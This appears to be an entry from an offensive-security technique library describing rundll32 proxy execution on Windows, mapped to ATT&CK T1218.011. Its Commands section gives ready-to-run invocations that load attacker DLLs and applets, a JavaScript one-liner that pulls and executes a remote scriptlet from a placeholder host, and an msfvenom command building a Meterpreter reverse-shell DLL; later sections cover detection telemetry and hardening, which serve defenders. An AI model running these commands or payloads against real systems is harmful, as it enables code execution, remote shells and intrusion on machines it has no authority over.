---
id: EXE-RUNDLL32
title: "Rundll32 Proxy Execution"
category: execution
attack: ["T1218.011"]
platforms: ["windows"]
tags: ["lolbas", "proxy-execution", "dll", "signed-binary"]
tools: ["rundll32", "msfvenom", "LOLBAS"]
risk: medium
---
# Rundll32 Proxy Execution

> **ATT&CK:** T1218.011 · **Category:** Execution · **Platforms:** windows · **OPSEC risk:** medium

## Overview

rundll32.exe is a signed Microsoft binary that loads a DLL and invokes one of its exported functions, which attackers abuse to proxy execution of malicious DLLs, Control Panel applets, scriptlets and inline JavaScript through a trusted process. It is a well-documented LOLBAS technique used to run payloads while blending into normal system activity. Some variants execute code with no DLL on disk via the javascript:/mshtml trick.

## Commands

```bash
# Call a named exported function in an attacker-supplied DLL (the function must match the DllMain/entry convention).
rundll32.exe <DLL_PATH>,<ExportName>
# Invoke an export by ordinal when the DLL's functions are unnamed.
rundll32.exe <DLL_PATH>,#<ORDINAL>
# Execute a Control Panel applet (a renamed DLL) through the trusted shell32.dll.
rundll32.exe shell32.dll,Control_RunDLL <PATH>\payload.cpl
# LOLBAS proxy that launches an HTA via a signed Windows binary.
rundll32.exe url.dll,OpenURL "C:\<PATH>\payload.hta"
# Inline JavaScript scriptlet execution with no DLL on disk, pulling a remote .sct from <LHOST>.
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();GetObject("script:https://<LHOST>/a.sct")
# Build the payload DLL referenced by the rundll32 invocations above.
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f dll -o <OUTPUT>.dll
```

## Detection & OPSEC

Sysmon Event ID 1 / Security 4688 showing rundll32.exe with no DLL argument, with 'javascript:', 'url.dll,OpenURL' or 'shell32.dll,Control_RunDLL', or launching an unusual export; Sysmon Event ID 7 (image load) for unsigned DLLs loaded from user-writable or temp paths; and Sysmon Event ID 3 if rundll32 makes an outbound connection (it rarely talks to the Internet legitimately). The javascript: and .sct variants also generate script/AMSI telemetry. rundll32 runs constantly for legitimate reasons, so detection keys on anomalous arguments, child processes, network egress and parent anomalies (e.g. winword.exe -> rundll32.exe).

## Remediation

Enforce WDAC/AppLocker and apply Microsoft's recommended block rules. Enable Attack Surface Reduction rules such as 'Block executable content from email client and webmail', 'Block process creations originating from PSExec and WMI commands', and 'Block all Office applications from creating child processes' to break common rundll32 chains. Block rundll32 from making network connections via host firewall/EDR policy, and alert on rundll32 with javascript:/scriptlet arguments or loading DLLs from user-writable paths.

## References

- https://attack.mitre.org/techniques/T1218/011/
- https://lolbas-project.github.io/lolbas/Binaries/Rundll32/
- https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference

